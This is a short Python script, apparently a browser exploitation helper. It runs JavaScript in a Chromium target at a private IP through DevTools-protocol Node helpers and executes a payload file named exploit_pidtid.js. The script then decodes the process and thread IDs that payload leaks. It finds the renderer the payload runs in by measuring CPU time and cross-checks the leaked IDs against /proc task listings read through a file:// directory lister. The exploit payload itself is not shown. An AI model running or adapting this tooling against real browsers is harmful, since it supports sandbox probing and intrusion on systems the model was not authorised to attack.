import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd,t=25):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def procs():
    out=run("timeout 15 node /tmp/getprocessinfo.mjs",16)
    try: return json.loads(out.strip().splitlines()[-1])
    except Exception: return None
def tasks(pid):
    out=run("timeout 15 node /tmp/list_dir2.mjs 'file:///proc/%s/task/' 800 noback"%pid,16)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [int(x) for x in d['names'] if x.isdigit()]
    except Exception: return []
def busy(ms=900):
    run('timeout 20 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,21)
s1=procs(); busy()
out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
m=re.search(r'ret=(\d+)',out); r=int(m.group(1)) if m else 0
s2=procs() or []
ours=None;best=0
for a in s2:
    o=[x for x in s1 if x['id']==a['id']]
    d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
    if a['type']=='renderer' and d>best and d>0.35: best=d; ours=a['id']
res={'P':r>>16,'T':r&0xffff,'G':ours,'cpu':round(best,2),'procs':[(x['id'],x['type']) for x in s2],'tasklists':{}}
for x in s2:
    if x['type'] in ('renderer','browser','GPU'):
        t=tasks(x['id']); res['tasklists'][x['id']]={'n':len(t),'has_P':(r>>16) in t,'has_T':(r&0xffff) in t,'t':t[:8]}
print(json.dumps(res,indent=1))
